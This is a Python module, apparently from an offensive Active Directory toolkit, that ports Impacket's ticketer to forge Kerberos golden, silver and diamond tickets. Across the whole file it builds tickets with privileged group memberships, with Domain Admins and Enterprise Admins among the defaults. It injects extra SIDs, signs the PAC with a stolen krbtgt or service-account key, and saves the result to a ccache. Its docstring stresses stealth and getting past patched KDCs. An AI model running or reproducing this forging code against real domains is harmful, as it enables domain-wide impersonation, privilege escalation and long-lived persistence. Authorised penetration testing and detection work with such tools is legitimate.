"""Golden/silver/diamond ticket forging (kerberos.ticketer, DESIGN.md §9
P3 "high-impact"). Mirrors Impacket's ticketer.py: builds a TGT (golden,
no --spn) or Service Ticket (silver, with --spn) either entirely from
scratch (no KDC traffic at all — pure local crypto, same category as
get-tgt/get-st's "only a local ccache file is written") or, with
--request, as a *diamond* ticket (requests a real template TGT/TGS from
the KDC first, then customizes just the PAC — stealthier, since every
other field matches a KDC-issued ticket).

Not implemented, same reasoning as get-st.py's own cut scope:
  - `-impersonate` (Sapphire ticket, S4U2Self+U2U PAC extraction/
    re-signing) — a materially different, much more involved attack than
    golden/silver/diamond, left for a future module if ever needed.
  - `-keytab` (load the signing key from a keytab instead of --key-nthash/
    --key-aes) and `-extra-pac` (UPN_DNS_INFO) — niche conveniences.

The forging key (--key-nthash/--key-aes: the krbtgt account's secret for
a golden ticket, or the target service account's for a silver one) is
intentionally a separate pair of options from the shared -H/--hash/--aes
auth flags, which here only ever authenticate the *real* domain account
--request uses to fetch the template ticket — a completely different
credential, the same distinction ticketer.py itself draws between its
top-level -nthash/-aesKey and its `authentication` argument group.
"""
from __future__ import annotations

import datetime
import os
import random
import string
from binascii import unhexlify
from calendar import timegm
from dataclasses import dataclass
from time import strptime
from typing import Optional

from froot.domains.ad.proto.auth import AuthContext

try:
    from pyasn1.codec.der import decoder, encoder
    from pyasn1.type.univ import noValue
    from impacket.dcerpc.v5.dtypes import RPC_SID, SID
    from impacket.dcerpc.v5.ndr import NDRULONG
    from impacket.krb5.ccache import CCache
    from impacket.dcerpc.v5.samr import (
        NULL,
        SE_GROUP_ENABLED,
        SE_GROUP_ENABLED_BY_DEFAULT,
        SE_GROUP_MANDATORY,
        USER_DONT_EXPIRE_PASSWORD,
        USER_NORMAL_ACCOUNT,
        GROUP_MEMBERSHIP,
    )
    from impacket.krb5 import constants, pac
    from impacket.krb5.asn1 import (
        AD_IF_RELEVANT,
        AS_REP,
        TGS_REP,
        AuthorizationData,
        ETYPE_INFO2,
        EncASRepPart,
        EncTGSRepPart,
        EncTicketPart,
    )
    from impacket.krb5.constants import (
        ApplicationTagNumbers,
        AuthorizationDataType,
        ChecksumTypes,
        EncryptionTypes,
        PrincipalNameType,
        ProtocolVersionNumber,
        TicketFlags,
        encodeFlags,
    )
    from impacket.krb5.crypto import Key, _enctype_table, get_kerberos_key_for_enctype
    from impacket.krb5.kerberosv5 import KerberosError, getKerberosTGS, getKerberosTGT
    from impacket.krb5.pac import (
        KERB_SID_AND_ATTRIBUTES,
        PAC_ATTRIBUTE_INFO,
        PAC_ATTRIBUTES_INFO,
        PAC_CLIENT_INFO,
        PAC_CLIENT_INFO_TYPE,
        PAC_LOGON_INFO,
        PAC_PRIVSVR_CHECKSUM,
        PAC_REQUESTOR,
        PAC_REQUESTOR_INFO,
        PAC_SERVER_CHECKSUM,
        PAC_SIGNATURE_DATA,
        PKERB_SID_AND_ATTRIBUTES_ARRAY,
        KERB_VALIDATION_INFO,
        VALIDATION_INFO,
    )
    from impacket.krb5.types import KerberosTime, Principal
except ImportError:  # pragma: no cover - exercised only when impacket is absent
    constants = None


class TicketerError(Exception):
    pass


def _require_impacket() -> None:
    if constants is None:
        raise TicketerError("the 'impacket' package is required for ticket forging — pip install impacket")


@dataclass
class ForgedTicket:
    data: bytes
    session_key: "Key"
    is_tgt: bool  # golden (TGT) vs silver (Service Ticket) — decides fromTGT() vs fromTGS() on save


class Ticketer:
    def __init__(
        self, *, target: str, domain: str, domain_sid: str,
        key_nthash: Optional[str] = None, key_aes: Optional[str] = None,
        spn: Optional[str] = None, groups: str = "513,512,520,518,519",
        extra_sid: Optional[str] = None, user_id: str = "500",
        old_pac: bool = False, duration_hours: int = 87600,
    ) -> None:
        _require_impacket()
        if not key_nthash and not key_aes:
            raise TicketerError("--key-nthash or --key-aes is required (the krbtgt/service account's own secret)")
        self.target = target
        self.domain = domain
        self.domain_sid = domain_sid
        self.key_nthash = key_nthash
        self.key_aes = key_aes
        self.groups = groups
        self.extra_sid = extra_sid
        self.user_id = user_id
        self.old_pac = old_pac
        self.duration_hours = duration_hours
        if spn:
            self.service, self.server = spn.split("/", 1)
        else:
            self.service, self.server = "krbtgt", domain
        self.is_tgt = self.domain == self.server
        self._requested_ticket_times = None

    # -- small helpers, verbatim from ticketer.py (MS-PAC FILETIME/padding math) --
    @staticmethod
    def _filetime(unix_time: int) -> int:
        return unix_time * 10000000 + 116444736000000000

    @staticmethod
    def _pad_length(data_length: int) -> int:
        return pac.get_pad_length(data_length)

    def _random_session_key_bytes(self, keytype: int) -> str:
        length = 32 if keytype == EncryptionTypes.aes256_cts_hmac_sha1_96.value else 16
        return "".join(random.choice(string.ascii_letters) for _ in range(length))

    # -- template ticket (the real KDC-issued one, --request only) --------
    def _extract_reply_ticket_times(self, kdc_rep, reply_key) -> dict:
        cipher = _enctype_table[int(kdc_rep["enc-part"]["etype"])]
        key_usage, enc_spec = (3, EncASRepPart) if self.is_tgt else (8, EncTGSRepPart)
        plain = cipher.decrypt(reply_key, key_usage, kdc_rep["enc-part"]["cipher"])
        enc_part = decoder.decode(plain, asn1Spec=enc_spec())[0]
        start = enc_part["starttime"] if enc_part["starttime"].hasValue() else enc_part["authtime"]
        renew_till = enc_part["renew-till"] if enc_part["renew-till"].hasValue() else enc_part["endtime"]
        return {
            "authtime": enc_part["authtime"].clone(), "starttime": start.clone(),
            "endtime": enc_part["endtime"].clone(), "renew-till": renew_till.clone(),
        }

    def _request_template(self, auth: AuthContext, dc_ip: Optional[str]):
        """--request: fetch a real TGT (golden) or TGT+TGS (silver) from
        the KDC to use as the template kdcRep, the same way diamond
        tickets work — everything but the PAC comes straight from a
        legitimately issued ticket."""
        if auth.nt_hash:
            lmhash, nthash = unhexlify(auth.lm_hash), unhexlify(auth.nt_hash_only)
        else:
            lmhash, nthash = b"", b""
        user_name = Principal(auth.username, type=PrincipalNameType.NT_PRINCIPAL.value)
        try:
            tgt, cipher, old_session_key, session_key = getKerberosTGT(
                user_name, auth.password or "", self.domain, lmhash, nthash, None, dc_ip,
            )
        except KerberosError as exc:
            raise TicketerError(f"--request TGT fetch failed: {exc}") from exc
        self._tgt, self._tgt_cipher, self._tgt_session_key = tgt, cipher, session_key

        if self.is_tgt:
            kdc_rep = decoder.decode(tgt, asn1Spec=AS_REP())[0]
        else:
            server_name = Principal(f"{self.service}/{self.server}", type=PrincipalNameType.NT_SRV_INST.value)
            try:
                tgs, _c, _old, _new = getKerberosTGS(server_name, self.domain, dc_ip, tgt, cipher, session_key)
            except KerberosError as exc:
                raise TicketerError(f"--request TGS fetch failed: {exc}") from exc
            kdc_rep = decoder.decode(tgs, asn1Spec=TGS_REP())[0]
        self._requested_ticket_times = self._extract_reply_ticket_times(kdc_rep, old_session_key)

        ticket_cipher = int(kdc_rep["ticket"]["enc-part"]["etype"])
        enc_part_cipher = int(kdc_rep["enc-part"]["etype"])
        if EncryptionTypes.rc4_hmac.value in (ticket_cipher, enc_part_cipher) and not self.key_nthash:
            raise TicketerError("the template ticket uses rc4_hmac — supply --key-nthash as well")
        if EncryptionTypes.aes128_cts_hmac_sha1_96.value in (ticket_cipher, enc_part_cipher) and not self.key_aes:
            raise TicketerError("the template ticket uses AES128 — supply --key-aes (128-bit) as well")
        if EncryptionTypes.aes256_cts_hmac_sha1_96.value in (ticket_cipher, enc_part_cipher) and not self.key_aes:
            raise TicketerError("the template ticket uses AES256 — supply --key-aes (256-bit) as well")

        kdc_rep["cname"]["name-type"] = PrincipalNameType.NT_PRINCIPAL.value
        kdc_rep["cname"]["name-string"] = noValue
        kdc_rep["cname"]["name-string"][0] = self.target
        return kdc_rep

    def _extract_original_pac_fields(self, kdc_rep) -> dict:
        """Diamond ticket: preserve the real KDC-issued PAC_REQUESTOR/
        PAC_ATTRIBUTES (KB5008380/KB5020009) — a fully-patched KDC
        rejects a TGS-REQ in cross-realm referral with KDC_ERR_TGT_REVOKED
        if these are missing or fabricated."""
        preserved: dict = {}
        try:
            ticket_cipher = int(kdc_rep["ticket"]["enc-part"]["etype"])
            cipher_text = kdc_rep["ticket"]["enc-part"]["cipher"].asOctets()
            key = (
                Key(ticket_cipher, unhexlify(self.key_nthash))
                if ticket_cipher == EncryptionTypes.rc4_hmac.value
                else Key(ticket_cipher, unhexlify(self.key_aes))
            )
            cipher = _enctype_table[ticket_cipher]
            plain = cipher.decrypt(key, 2, cipher_text)
            enc_ticket_part = decoder.decode(plain, asn1Spec=EncTicketPart())[0]
            ad_if_relevant = decoder.decode(
                enc_ticket_part["authorization-data"][0]["ad-data"], asn1Spec=AD_IF_RELEVANT()
            )[0]
            pac_type = pac.PACTYPE(ad_if_relevant[0]["ad-data"].asOctets())
            buff = pac_type["Buffers"]
            for _ in range(pac_type["cBuffers"]):
                info_buffer = pac.PAC_INFO_BUFFER(buff)
                data = pac_type["Buffers"][info_buffer["Offset"] - 8:][: info_buffer["cbBufferSize"]]
                buff = buff[len(info_buffer):]
                if info_buffer["ulType"] == PAC_REQUESTOR_INFO:
                    preserved[PAC_REQUESTOR_INFO] = data
                elif info_buffer["ulType"] == PAC_ATTRIBUTES_INFO:
                    preserved[PAC_ATTRIBUTES_INFO] = data
        except Exception:
            pass  # best-effort — fabricated PAC_REQUESTOR is the fallback, may fail on patched KDCs
        return preserved

    # -- PAC construction (mirrors ticketer.py's createBasic*/customizeTicket) --
    def _create_basic_validation_info(self) -> "VALIDATION_INFO":
        kerbdata = KERB_VALIDATION_INFO()
        now = timegm(datetime.datetime.now(datetime.timezone.utc).timetuple())
        filetime = self._filetime(now)

        kerbdata["LogonTime"]["dwLowDateTime"] = filetime & 0xFFFFFFFF
        kerbdata["LogonTime"]["dwHighDateTime"] = filetime >> 32
        kerbdata["LogoffTime"]["dwLowDateTime"] = 0xFFFFFFFF
        kerbdata["LogoffTime"]["dwHighDateTime"] = 0x7FFFFFFF
        kerbdata["KickOffTime"]["dwLowDateTime"] = 0xFFFFFFFF
        kerbdata["KickOffTime"]["dwHighDateTime"] = 0x7FFFFFFF
        kerbdata["PasswordLastSet"]["dwLowDateTime"] = filetime & 0xFFFFFFFF
        kerbdata["PasswordLastSet"]["dwHighDateTime"] = filetime >> 32
        kerbdata["PasswordCanChange"]["dwLowDateTime"] = 0
        kerbdata["PasswordCanChange"]["dwHighDateTime"] = 0
        kerbdata["PasswordMustChange"]["dwLowDateTime"] = 0xFFFFFFFF
        kerbdata["PasswordMustChange"]["dwHighDateTime"] = 0x7FFFFFFF

        kerbdata["EffectiveName"] = self.target
        kerbdata["FullName"] = ""
        kerbdata["LogonScript"] = ""
        kerbdata["ProfilePath"] = ""
        kerbdata["HomeDirectory"] = ""
        kerbdata["HomeDirectoryDrive"] = ""
        kerbdata["LogonCount"] = 500
        kerbdata["BadPasswordCount"] = 0
        kerbdata["UserId"] = int(self.user_id)

        groups = self.groups.split(",")
        kerbdata["PrimaryGroupId"] = int(groups[0]) if groups else 513
        kerbdata["GroupCount"] = len(groups)
        for group in groups:
            membership = GROUP_MEMBERSHIP()
            group_id = NDRULONG()
            group_id["Data"] = int(group)
            membership["RelativeId"] = group_id
            membership["Attributes"] = SE_GROUP_MANDATORY | SE_GROUP_ENABLED_BY_DEFAULT | SE_GROUP_ENABLED
            kerbdata["GroupIds"].append(membership)

        kerbdata["UserFlags"] = 0
        kerbdata["UserSessionKey"] = b"\x00" * 16
        kerbdata["LogonServer"] = ""
        kerbdata["LogonDomainName"] = self.domain.upper()
        kerbdata["LogonDomainId"].fromCanonical(self.domain_sid)
        kerbdata["LMKey"] = b"\x00" * 8
        kerbdata["UserAccountControl"] = USER_NORMAL_ACCOUNT | USER_DONT_EXPIRE_PASSWORD
        kerbdata["SubAuthStatus"] = 0
        kerbdata["LastSuccessfulILogon"]["dwLowDateTime"] = 0
        kerbdata["LastSuccessfulILogon"]["dwHighDateTime"] = 0
        kerbdata["LastFailedILogon"]["dwLowDateTime"] = 0
        kerbdata["LastFailedILogon"]["dwHighDateTime"] = 0
        kerbdata["FailedILogonCount"] = 0
        kerbdata["Reserved3"] = 0
        kerbdata["ResourceGroupDomainSid"] = NULL
        kerbdata["ResourceGroupCount"] = 0
        kerbdata["ResourceGroupIds"] = NULL

        validation_info = VALIDATION_INFO()
        validation_info["Data"] = kerbdata
        return validation_info

    @staticmethod
    def _create_attributes_info_pac(pac_infos: dict) -> None:
        attrs = PAC_ATTRIBUTE_INFO()
        attrs["FlagsLength"] = 2
        attrs["Flags"] = 1
        pac_infos[PAC_ATTRIBUTES_INFO] = attrs.getData()

    def _create_requestor_info_pac(self, pac_infos: dict) -> None:
        requestor = PAC_REQUESTOR()
        requestor["UserSid"] = SID()
        requestor["UserSid"].fromCanonical(f"{self.domain_sid}-{self.user_id}")
        pac_infos[PAC_REQUESTOR_INFO] = requestor.getData()

    def _create_basic_pac(self, kdc_rep) -> dict:
        validation_info = self._create_basic_validation_info()
        pac_infos: dict = {PAC_LOGON_INFO: validation_info.getData() + validation_info.getDataReferents()}

        srv_checksum, priv_checksum = PAC_SIGNATURE_DATA(), PAC_SIGNATURE_DATA()
        if kdc_rep["ticket"]["enc-part"]["etype"] == EncryptionTypes.rc4_hmac.value:
            srv_checksum["SignatureType"] = priv_checksum["SignatureType"] = ChecksumTypes.hmac_md5.value
            srv_checksum["Signature"] = priv_checksum["Signature"] = b"\x00" * 16
        else:
            srv_checksum["Signature"] = priv_checksum["Signature"] = b"\x00" * 12
            sig_type = (
                ChecksumTypes.hmac_sha1_96_aes256.value if len(self.key_aes) == 64
                else ChecksumTypes.hmac_sha1_96_aes128.value
            )
            srv_checksum["SignatureType"] = priv_checksum["SignatureType"] = sig_type
        pac_infos[PAC_SERVER_CHECKSUM] = srv_checksum.getData()
        pac_infos[PAC_PRIVSVR_CHECKSUM] = priv_checksum.getData()

        client_info = PAC_CLIENT_INFO()
        client_info["Name"] = self.target.encode("utf-16le")
        client_info["NameLength"] = len(client_info["Name"])
        pac_infos[PAC_CLIENT_INFO_TYPE] = client_info.getData()

        if not self.old_pac:
            self._create_attributes_info_pac(pac_infos)
            self._create_requestor_info_pac(pac_infos)
        return pac_infos

    def _create_basic_ticket(self, auth: Optional[AuthContext], dc_ip: Optional[str]):
        if auth is not None:
            kdc_rep = self._request_template(auth, dc_ip)
        else:
            kdc_rep = (AS_REP() if self.is_tgt else TGS_REP())
            kdc_rep["msg-type"] = (
                ApplicationTagNumbers.AS_REP.value if self.is_tgt else ApplicationTagNumbers.TGS_REP.value
            )
            kdc_rep["pvno"] = 5
            if not self.key_nthash:
                kdc_rep["padata"] = noValue
                kdc_rep["padata"][0] = noValue
                kdc_rep["padata"][0]["padata-type"] = constants.PreAuthenticationDataTypes.PA_ETYPE_INFO2.value
                etype2 = ETYPE_INFO2()
                etype2[0] = noValue
                etype2[0]["etype"] = (
                    EncryptionTypes.aes256_cts_hmac_sha1_96.value if len(self.key_aes) == 64
                    else EncryptionTypes.aes128_cts_hmac_sha1_96.value
                )
                etype2[0]["salt"] = f"{self.domain.upper()}{self.target}"
                kdc_rep["padata"][0]["padata-value"] = encoder.encode(etype2)

            kdc_rep["crealm"] = self.domain.upper()
            kdc_rep["cname"] = noValue
            kdc_rep["cname"]["name-type"] = PrincipalNameType.NT_PRINCIPAL.value
            kdc_rep["cname"]["name-string"] = noValue
            kdc_rep["cname"]["name-string"][0] = self.target

            kdc_rep["ticket"] = noValue
            kdc_rep["ticket"]["tkt-vno"] = ProtocolVersionNumber.pvno.value
            kdc_rep["ticket"]["realm"] = self.domain.upper()
            kdc_rep["ticket"]["sname"] = noValue
            kdc_rep["ticket"]["sname"]["name-string"] = noValue
            kdc_rep["ticket"]["sname"]["name-string"][0] = self.service
            if self.is_tgt:
                kdc_rep["ticket"]["sname"]["name-type"] = PrincipalNameType.NT_SRV_INST.value
                kdc_rep["ticket"]["sname"]["name-string"][1] = self.domain.upper()
            else:
                kdc_rep["ticket"]["sname"]["name-type"] = PrincipalNameType.NT_PRINCIPAL.value
                kdc_rep["ticket"]["sname"]["name-string"][1] = self.server

            kdc_rep["ticket"]["enc-part"] = noValue
            kdc_rep["ticket"]["enc-part"]["kvno"] = 2
            kdc_rep["enc-part"] = noValue
            etype = (
                EncryptionTypes.aes256_cts_hmac_sha1_96.value if (not self.key_nthash and len(self.key_aes) == 64)
                else EncryptionTypes.aes128_cts_hmac_sha1_96.value if not self.key_nthash
                else EncryptionTypes.rc4_hmac.value
            )
            kdc_rep["ticket"]["enc-part"]["etype"] = etype
            kdc_rep["enc-part"]["etype"] = etype
            kdc_rep["enc-part"]["kvno"] = 2
            kdc_rep["enc-part"]["cipher"] = noValue

        pac_infos = self._create_basic_pac(kdc_rep)

        if auth is not None and not self.old_pac and auth.username.lower() == self.target.lower():
            original = self._extract_original_pac_fields(kdc_rep)
            pac_infos.update(original)

        return kdc_rep, pac_infos

    def _customize_ticket(self, kdc_rep, pac_infos):
        duration = datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(hours=self.duration_hours)

        enc_ticket_part = EncTicketPart()
        flags = [TicketFlags.forwardable.value, TicketFlags.proxiable.value, TicketFlags.renewable.value]
        if self.is_tgt:
            flags.append(TicketFlags.initial.value)
        flags.append(TicketFlags.pre_authent.value)
        enc_ticket_part["flags"] = encodeFlags(flags)
        enc_ticket_part["key"] = noValue
        enc_ticket_part["key"]["keytype"] = kdc_rep["ticket"]["enc-part"]["etype"]
        enc_ticket_part["key"]["keyvalue"] = self._random_session_key_bytes(enc_ticket_part["key"]["keytype"])

        enc_ticket_part["crealm"] = self.domain.upper()
        enc_ticket_part["cname"] = noValue
        enc_ticket_part["cname"]["name-type"] = PrincipalNameType.NT_PRINCIPAL.value
        enc_ticket_part["cname"]["name-string"] = noValue
        enc_ticket_part["cname"]["name-string"][0] = self.target

        enc_ticket_part["transited"] = noValue
        enc_ticket_part["transited"]["tr-type"] = 0
        enc_ticket_part["transited"]["contents"] = ""
        if self._requested_ticket_times is not None:
            enc_ticket_part["authtime"] = self._requested_ticket_times["authtime"].clone()
            enc_ticket_part["starttime"] = self._requested_ticket_times["starttime"].clone()
            enc_ticket_part["endtime"] = self._requested_ticket_times["endtime"].clone()
            enc_ticket_part["renew-till"] = self._requested_ticket_times["renew-till"].clone()
        else:
            now = datetime.datetime.now(datetime.timezone.utc)
            enc_ticket_part["authtime"] = KerberosTime.to_asn1(now)
            enc_ticket_part["starttime"] = KerberosTime.to_asn1(now)
            enc_ticket_part["endtime"] = KerberosTime.to_asn1(duration)
            enc_ticket_part["renew-till"] = KerberosTime.to_asn1(duration)
        enc_ticket_part["authorization-data"] = noValue
        enc_ticket_part["authorization-data"][0] = noValue
        enc_ticket_part["authorization-data"][0]["ad-type"] = AuthorizationDataType.AD_IF_RELEVANT.value
        enc_ticket_part["authorization-data"][0]["ad-data"] = noValue

        if PAC_LOGON_INFO not in pac_infos:
            raise TicketerError("PAC_LOGON_INFO missing — aborting")
        validation_info = VALIDATION_INFO()
        validation_info.fromString(pac_infos[PAC_LOGON_INFO])
        validation_info.fromStringReferents(pac_infos[PAC_LOGON_INFO], len(validation_info.getData()))

        validation_info["Data"]["LogonDomainName"] = self.domain.upper()
        validation_info["Data"]["EffectiveName"] = self.target
        groups = self.groups.split(",")
        validation_info["Data"]["GroupIds"] = []
        validation_info["Data"]["GroupCount"] = len(groups)
        for group in groups:
            membership = GROUP_MEMBERSHIP()
            group_id = NDRULONG()
            group_id["Data"] = int(group)
            membership["RelativeId"] = group_id
            membership["Attributes"] = SE_GROUP_MANDATORY | SE_GROUP_ENABLED_BY_DEFAULT | SE_GROUP_ENABLED
            validation_info["Data"]["GroupIds"].append(membership)

        if self.extra_sid:
            if validation_info["Data"]["SidCount"] == 0:
                validation_info["Data"]["UserFlags"] |= 0x20
                validation_info["Data"]["ExtraSids"] = PKERB_SID_AND_ATTRIBUTES_ARRAY()
            for extra in self.extra_sid.split(","):
                validation_info["Data"]["SidCount"] += 1
                record = KERB_SID_AND_ATTRIBUTES()
                sid = RPC_SID()
                sid.fromCanonical(extra)
                record["Sid"] = sid
                record["Attributes"] = SE_GROUP_MANDATORY | SE_GROUP_ENABLED_BY_DEFAULT | SE_GROUP_ENABLED
                validation_info["Data"]["ExtraSids"].append(record)
        else:
            validation_info["Data"]["ExtraSids"] = NULL

        pac_infos[PAC_LOGON_INFO] = validation_info.getData() + validation_info.getDataReferents()

        for key in (PAC_SERVER_CHECKSUM, PAC_PRIVSVR_CHECKSUM):
            if key not in pac_infos:
                raise TicketerError(f"PAC buffer {key} missing — aborting")
            checksum = PAC_SIGNATURE_DATA(pac_infos[key])
            checksum["Signature"] = (
                b"\x00" * 12 if checksum["SignatureType"] in (
                    ChecksumTypes.hmac_sha1_96_aes256.value, ChecksumTypes.hmac_sha1_96_aes128.value,
                ) else b"\x00" * 16
            )
            pac_infos[key] = checksum.getData()

        if PAC_CLIENT_INFO_TYPE not in pac_infos:
            raise TicketerError("PAC_CLIENT_INFO_TYPE missing — aborting")
        client_info = PAC_CLIENT_INFO(pac_infos[PAC_CLIENT_INFO_TYPE])
        auth_time_unix = timegm(strptime(str(enc_ticket_part["authtime"]), "%Y%m%d%H%M%SZ"))
        client_info["ClientId"] = self._filetime(auth_time_unix)
        pac_infos[PAC_CLIENT_INFO_TYPE] = client_info.getData()

        enc_rep_part = EncASRepPart() if self.is_tgt else EncTGSRepPart()
        enc_rep_part["key"] = noValue
        enc_rep_part["key"]["keytype"] = enc_ticket_part["key"]["keytype"]
        enc_rep_part["key"]["keyvalue"] = enc_ticket_part["key"]["keyvalue"]
        enc_rep_part["last-req"] = noValue
        enc_rep_part["last-req"][0] = noValue
        enc_rep_part["last-req"][0]["lr-type"] = 0
        enc_rep_part["last-req"][0]["lr-value"] = KerberosTime.to_asn1(datetime.datetime.now(datetime.timezone.utc))
        enc_rep_part["nonce"] = 123456789
        enc_rep_part["key-expiration"] = KerberosTime.to_asn1(duration)
        enc_rep_part["flags"] = list(enc_ticket_part["flags"])
        enc_rep_part["authtime"] = str(enc_ticket_part["authtime"])
        enc_rep_part["endtime"] = str(enc_ticket_part["endtime"])
        enc_rep_part["starttime"] = str(enc_ticket_part["starttime"])
        enc_rep_part["renew-till"] = str(enc_ticket_part["renew-till"])
        enc_rep_part["srealm"] = self.domain.upper()
        enc_rep_part["sname"] = noValue
        enc_rep_part["sname"]["name-string"] = noValue
        enc_rep_part["sname"]["name-string"][0] = self.service
        if self.is_tgt:
            enc_rep_part["sname"]["name-type"] = PrincipalNameType.NT_SRV_INST.value
            enc_rep_part["sname"]["name-string"][1] = self.domain.upper()
        else:
            enc_rep_part["sname"]["name-type"] = PrincipalNameType.NT_PRINCIPAL.value
            enc_rep_part["sname"]["name-string"][1] = self.server

        return enc_rep_part, enc_ticket_part, pac_infos

    def _sign_encrypt_ticket(self, kdc_rep, enc_rep_part, enc_ticket_part, pac_infos) -> ForgedTicket:
        buffer_order = [PAC_LOGON_INFO, PAC_CLIENT_INFO_TYPE]
        for optional in (PAC_ATTRIBUTES_INFO, PAC_REQUESTOR_INFO):
            if optional in pac_infos:
                buffer_order.append(optional)
        buffer_order.extend([PAC_SERVER_CHECKSUM, PAC_PRIVSVR_CHECKSUM])

        pac_type = pac.sign_pac(
            pac_infos, aes_key=self.key_aes, nt_hash=self.key_nthash,
            buffer_order=buffer_order, checksum_salt=constants.KERB_NON_KERB_CKSUM_SALT,
        )

        auth_data = AuthorizationData()
        auth_data[0] = noValue
        auth_data[0]["ad-type"] = AuthorizationDataType.AD_WIN2K_PAC.value
        auth_data[0]["ad-data"] = pac_type.getData()
        enc_ticket_part["authorization-data"][0]["ad-data"] = encoder.encode(auth_data)

        cipher = _enctype_table[kdc_rep["ticket"]["enc-part"]["etype"]]
        key = get_kerberos_key_for_enctype(cipher.enctype, nt_hash=self.key_nthash, generic_aes_key=self.key_aes)

        # Key Usage 2: Ticket, encrypted with the service (here: krbtgt, or
        # the target service account for a silver ticket) key.
        kdc_rep["ticket"]["enc-part"]["cipher"] = cipher.encrypt(key, 2, encoder.encode(enc_ticket_part), None)
        kdc_rep["ticket"]["enc-part"]["kvno"] = 2

        session_key = Key(cipher.enctype, enc_rep_part["key"]["keyvalue"].asOctets())
        # Key Usage 3 (AS-REP) / 8 (TGS-REP) — encrypted with the session
        # key, same as any real KDC reply; nobody actually reads this half.
        key_usage = 3 if self.is_tgt else 8
        kdc_rep["enc-part"]["cipher"] = cipher.encrypt(session_key, key_usage, encoder.encode(enc_rep_part), None)
        kdc_rep["enc-part"]["etype"] = cipher.enctype
        kdc_rep["enc-part"]["kvno"] = 1

        return ForgedTicket(data=encoder.encode(kdc_rep), session_key=session_key, is_tgt=self.is_tgt)

    def forge(self, *, request_auth: Optional[AuthContext] = None, dc_ip: Optional[str] = None) -> ForgedTicket:
        kdc_rep, pac_infos = self._create_basic_ticket(request_auth, dc_ip)
        enc_rep_part, enc_ticket_part, pac_infos = self._customize_ticket(kdc_rep, pac_infos)
        return self._sign_encrypt_ticket(kdc_rep, enc_rep_part, enc_ticket_part, pac_infos)


def save_ticket(ticket: ForgedTicket, path: str) -> None:
    """Write `ticket` to `path` as a ccache — merging into whatever's
    already at KRB5CCNAME if that's set and exists (mirrors ticketer.py's
    own saveTicket(), which lets you accumulate several forged tickets
    into one ccache instead of overwriting)."""
    krb5ccname = os.environ.get("KRB5CCNAME")
    ccache = CCache.loadFile(krb5ccname) if krb5ccname and os.path.isfile(krb5ccname) else CCache()
    if ticket.is_tgt:
        ccache.fromTGT(ticket.data, ticket.session_key, ticket.session_key)
    else:
        ccache.fromTGS(ticket.data, ticket.session_key, ticket.session_key)
    ccache.saveFile(path)
